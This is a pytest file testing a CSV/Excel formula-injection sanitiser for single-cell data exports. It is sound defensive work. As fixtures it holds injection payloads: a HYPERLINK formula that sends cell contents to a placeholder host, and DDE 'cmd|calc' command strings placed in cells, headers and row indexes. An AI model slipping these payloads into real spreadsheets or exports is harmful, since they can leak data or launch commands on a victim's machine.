"""Spreadsheet formula injection (sclab_web.csv_safe; docs/contracts/csv-safety.md): the cases TypeScript runs too
(tests/csv-safety-cases.json), the Export table through the rpc, a result table's CSV frame and the Excel export.
Synthetic data only."""

from __future__ import annotations

import csv
import io
import json
import re
import zipfile
from pathlib import Path

import anndata as ad
import numpy as np
import pandas as pd
import pytest

from sclab_web import csv_safe, rpc

CASES = json.loads((Path(__file__).parents[1] / "csv-safety-cases.json").read_text())
LINK = '=HYPERLINK("http://x/?"&A1,"c")'


@pytest.mark.parametrize("value,want", CASES)
def test_shared_cases(value, want):
    assert csv_safe.cell(value) == want


def test_non_text_is_not_touched():
    values = [-1.5e-10, float("-inf"), -1234567890123456, True, None, np.float32(-2.5)]
    assert all(csv_safe.cell(v) is v for v in values)


def test_array_formula_is_xlsx_only():
    assert csv_safe.cell("{=SUM(A1:A9)*2}") == "{=SUM(A1:A9)*2}"
    assert csv_safe.xlsx_cell("{=SUM(A1:A9)*2}") == "'{=SUM(A1:A9)*2}"
    assert csv_safe.xlsx_cell("{=A1*2}") == "{=A1*2}"  # 12 characters or fewer
    assert csv_safe.xlsx_cell(LINK) == "'" + LINK


def test_frame_leaves_numbers_and_the_original():
    df = pd.DataFrame({
        "@SUM(A1:A9)+cmd|x": pd.Categorical([LINK, "-/- KO"]),
        "score": [-1.5e-10, np.nan],
        "mixed": np.array([-1234567890123456, "\t123456789012345"], dtype=object),
    }, index=pd.Index(["+2+3+cmd|'calc'!A0", "c1"], name="barcode"))
    before = df.copy()
    out = csv_safe.frame(df)
    pd.testing.assert_frame_equal(df, before)
    assert list(out.columns) == ["'@SUM(A1:A9)+cmd|x", "score", "mixed"]
    assert list(out.index) == ["'+2+3+cmd|'calc'!A0", "c1"] and out.index.name == "barcode"
    assert out.iloc[:, 0].tolist() == ["'" + LINK, "-/- KO"]
    assert out["score"].dtype == df["score"].dtype
    assert out["mixed"].tolist() == [-1234567890123456, "'\t123456789012345"]


def test_export_table_through_the_rpc(monkeypatch):
    obs = pd.DataFrame({"@SUM(A1:A9)+cmd|x": [LINK, "-/- KO", "a\r=HYPERLINK(1)"],
                        "score": [-0.000123456789, -np.inf, 2.0]},
                       index=["=cmd|' /C calc'!A0", "c1-1", "c2-1"])
    a = ad.AnnData(np.zeros((3, 1), dtype=np.float32), obs=obs, var=pd.DataFrame(index=["CD4+"]))
    monkeypatch.setattr(rpc, "_adata", lambda: a)
    rpc.S.name = "ds"
    try:
        out = rpc.HANDLERS["table.export_csv"](table="obs", columns=list(obs.columns))
    finally:
        rpc.S.__init__()
        rpc._index_text.clear()
    assert f'"\'=HYPERLINK(""http://x/?""&A1,""c"")"' in out["text"]  # escaped, then quoted
    rows = list(csv.reader(io.StringIO(out["text"], newline="")))
    assert rows == [["barcode", "'@SUM(A1:A9)+cmd|x", "score"],
                    ["'=cmd|' /C calc'!A0", "'" + LINK, "-0.000123456789"],
                    ["c1-1", "-/- KO", "-inf"],
                    ["c2-1", "a\r=HYPERLINK(1)", "2.0"]]  # a CR inside a cell stays inside its quotes


def test_excel_export_has_no_formulas():
    pytest.importorskip("xlsxwriter")
    from sclab.tools.differential_expression import excel_bytes

    entry = {"table": pd.DataFrame({"gene": pd.Categorical([LINK, "{=SUM(A1:A9)*2}", "CD4+"]),
                                    "contrast": ["T_vs_rest"] * 3, "score": [-1.5, 2.0, 3.0]}),
             "params": {"groupby": "=1+1+1+1+1+1+1"}}

    def parts(data):
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            return {n: z.read(n).decode() for n in z.namelist() if n.endswith(".xml")}

    def formulas(data):
        return [f for n, x in parts(data).items() if n.startswith("xl/worksheets/") for f in re.findall(r"<f[ >]", x)]

    assert formulas(excel_bytes(entry))  # without the rule they are formulas
    out = excel_bytes(csv_safe.excel_entry(entry))
    assert not formulas(out)
    strings = parts(out)["xl/sharedStrings.xml"]
    assert "'=HYPERLINK(" in strings and "'{=SUM(A1:A9)*2}" in strings and "'=1+1+1+1+1+1+1" in strings
    assert entry["table"]["gene"].tolist()[0] == LINK  # the stored result is not changed
